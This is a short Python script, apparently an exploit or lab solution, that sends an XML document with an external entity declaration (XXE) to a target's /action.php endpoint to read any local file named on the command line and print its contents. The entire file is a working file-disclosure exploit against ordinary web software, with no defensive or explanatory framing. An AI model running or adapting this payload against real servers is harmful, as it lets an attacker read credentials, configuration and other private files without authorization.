import sys
import urllib.request


base = sys.argv[1].rstrip("/")
path = sys.argv[2]
xml = f'''<?xml version="1.0"?>
<!DOCTYPE x [<!ENTITY file SYSTEM "file://{path}">]>
<x>&file;</x>'''.encode()
request = urllib.request.Request(
    base + "/action.php", data=xml, headers={"Content-Type": "application/xml"}
)
print(urllib.request.urlopen(request, timeout=10).read().decode(errors="replace"))
